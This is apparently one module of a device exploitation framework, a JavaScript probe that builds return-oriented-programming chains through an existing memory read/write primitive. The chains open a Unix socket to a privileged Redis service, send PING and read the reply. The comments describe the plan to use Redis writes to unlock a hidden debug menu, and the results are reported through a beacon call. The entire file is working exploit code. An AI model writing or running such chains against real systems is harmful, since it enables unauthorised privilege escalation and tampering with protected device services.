// probe208 — connect to /system_tmp/redis.sock and send a Redis PING.
//
// /system_tmp contains AF_UNIX sockets for privileged services (probe207),
// including redis.sock.  If the RCMgr registry is Redis-backed and reachable,
// a SET could enable the debug menu with no memory corruption.
//
//   round 0: socket(AF_UNIX, SOCK_STREAM, 0)
//   round 1: connect(fd, {AF_UNIX, "/system_tmp/redis.sock"}, 25)
//   round 2: fcntl(fd, F_SETFL, O_NONBLOCK); write(fd,"PING\r\n",6); read
const p208_SYS_SOCKET = 0x61;
const p208_SYS_CONNECT = 0x62;
const p208_SYS_WRITE = 4;
const p208_SYS_READ = 3;
const p208_SYS_FCNTL = 0x5c;
const p208_AF_UNIX = 1;
const p208_SOCK_STREAM = 1;
const p208_F_SETFL = 4;
const p208_O_NONBLOCK = 4;

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

let p208_sa = 0;
let p208_buf = 0;
let p208_cmd = 0;
let p208_fd = 0;
let p208_conn = 0;
let p208_w = 0;
let p208_r = 0;

function p208_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p208_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p208_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p208_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p208_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function poc_prepare() {
  p208_sa = malloc(0x80);
  p208_buf = malloc(0x200);
  p208_cmd = malloc(8);
  p208_fd = malloc(8);
  p208_conn = malloc(8);
  p208_w = malloc(8);
  p208_r = malloc(8);
  for (let i = 0; i < 0x80; i++) write8(p208_sa + i, 0);
  for (let i = 0; i < 0x200; i++) write8(p208_buf + i, 0);
  write8(p208_sa, 25);
  write8(p208_sa + 1, p208_AF_UNIX);
  write_string(p208_sa + 2, '/system_tmp/redis.sock');
  write8(p208_cmd, 0x50);
  write8(p208_cmd + 1, 0x49);
  write8(p208_cmd + 2, 0x4e);
  write8(p208_cmd + 3, 0x47);
  write8(p208_cmd + 4, 0x0d);
  write8(p208_cmd + 5, 0x0a);
  write64(p208_fd, 0);
  write64(p208_conn, 0);
  write64(p208_w, 0);
  write64(p208_r, 0);

  globalThis.PROBE_OUTPUTS = [{ addr: p208_buf, length: 0x40, tag: 'resp' }];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    const raw = p208_call(T, p208_SYS_SOCKET, [p208_AF_UNIX, p208_SOCK_STREAM, 0]);
    raw.push(T.pop_rdi, p208_fd, T.store_rax);
    return [{ raw, tag: 'socket' }];
  }

  if (round === 1) {
    const raw = p208_fd_call(T, p208_SYS_CONNECT, [T.pop_rsi, p208_sa, T.pop_rdx, 25]);
    raw.push(T.pop_rdi, p208_conn, T.store_rax);
    return [{ raw, tag: 'connect' }];
  }

  return [
    { raw: p208_fd_call(T, p208_SYS_FCNTL, [T.pop_rsi, p208_F_SETFL, T.pop_rdx, p208_O_NONBLOCK]), tag: 'nonblock' },
    { raw: p208_fd_call(T, p208_SYS_WRITE, [T.pop_rsi, p208_cmd, T.pop_rdx, 6]), tag: 'write_ping' },
    { raw: [T.pop_rdi, p208_w, T.store_rax], tag: 'save_w' },
    { raw: p208_fd_call(T, p208_SYS_READ, [T.pop_rsi, p208_buf, T.pop_rdx, 0x100]), tag: 'read_resp' },
    { raw: [T.pop_rdi, p208_r, T.store_rax], tag: 'save_r' },
  ];
}

function p208_text() {
  let s = '';
  for (let i = 0; i < 0x40; i++) {
    const c = stage_view.getUint8(p208_buf - native_context.stage.backing + i);
    s += c >= 32 && c < 127 ? String.fromCharCode(c) : '.';
  }
  return s;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 3;
}

function poc_finish() {
  beacon(
    'P208',
    `conn=0x${p208_u64(p208_conn).toString(16)}|w=0x${p208_u64(p208_w).toString(16)}|r=0x${p208_u64(p208_r).toString(16)}|resp=${p208_text()}`,
  );
}
